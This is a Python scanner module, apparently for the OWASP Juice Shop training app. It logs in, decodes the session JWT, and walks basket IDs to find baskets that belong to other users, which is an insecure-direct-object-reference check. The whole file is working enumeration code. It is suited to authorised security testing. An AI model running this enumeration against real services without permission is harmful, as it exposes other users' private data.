# scripts/idor.py
import base64, json
from typing import Any, Dict, List
import requests

def _b64url_decode(seg: str):
    seg += "=" * (-len(seg) % 4)
    return base64.urlsafe_b64decode(seg.encode("utf-8"))

def _decode_jwt_segments(token: str):
    parts = token.split(".")
    header = {}
    payload = {}
    try:
        header = json.loads(_b64url_decode(parts[0]).decode("utf-8"))
    except Exception:
        header = {}
    try:
        payload = json.loads(_b64url_decode(parts[1]).decode("utf-8"))
    except Exception:
        payload = {}
    return header, payload

def _login(base_url: str, email: str, password: str):
    url = base_url.rstrip("/") + "/rest/user/login"
    r = requests.post(url, json={"email": email, "password": password}, timeout=10)
    return r

def _extract_owner_from_basket_json(j: Any):
    # Try a few common places for owner/uid fields
    if not isinstance(j, dict):
        return None
    # many juice shop responses: {"data": {...}}
    data = j.get("data") if isinstance(j.get("data", None), dict) else j
    if isinstance(data, dict):
        for k in ("UserId", "userId", "ownerId", "user_id", "owner"):
            if k in data:
                return data.get(k)
        # fallbacks: check nested first item
        if isinstance(data.get("items"), list) and data["items"]:
            first = data["items"][0]
            for k in ("userId","UserId","ownerId"):
                if isinstance(first, dict) and k in first:
                    return first.get(k)
    return None

def check(base_url: str, email: str, password: str, max_id: int = 12) -> Dict[str, Any]:
    out = {"module":"idor", "base_url": base_url, "findings": [], "error": None}
    try:
        r = _login(base_url, email, password)
        if r.status_code != 200:
            out["error"] = f"Login failed: status {r.status_code}"
            return out
        j = r.json()
        token = (j.get("authentication") or {}).get("token")
        if not token:
            out["error"] = "Login response did not contain authentication.token"
            return out

        header, payload = _decode_jwt_segments(token)
        current_user = payload.get("data", {}).get("id") or payload.get("userId") or payload.get("id")
        out["current_user_id"] = current_user
        out["jwt_header"] = header
        out["jwt_payload_sample"] = {k: payload.get(k) for k in ("exp","iat","sub") if k in payload}

        # probe baskets
        for bid in range(1, max_id+1):
            url = f"{base_url.rstrip('/')}/rest/basket/{bid}"
            resp = requests.get(url, headers={"Authorization": f"Bearer {token}"}, timeout=10)
            finding = {"basket_id": bid, "status": resp.status_code}
            try:
                fj = resp.json()
                finding["json"] = fj
                owner = _extract_owner_from_basket_json(fj)
                finding["owner"] = owner
                finding["is_owner"] = (owner == current_user) if owner is not None and current_user is not None else None
            except Exception:
                finding["json"] = None
            out["findings"].append(finding)

        # summary
        out["summary"] = {
            "total_scanned": max_id,
            "accessible": [f["basket_id"] for f in out["findings"] if f.get("status")==200],
            "idor_examples": [f for f in out["findings"] if f.get("status")==200 and f.get("owner") is not None and f.get("is_owner") is False]
        }
        return out
    except Exception as e:
        out["error"] = str(e)
        return out
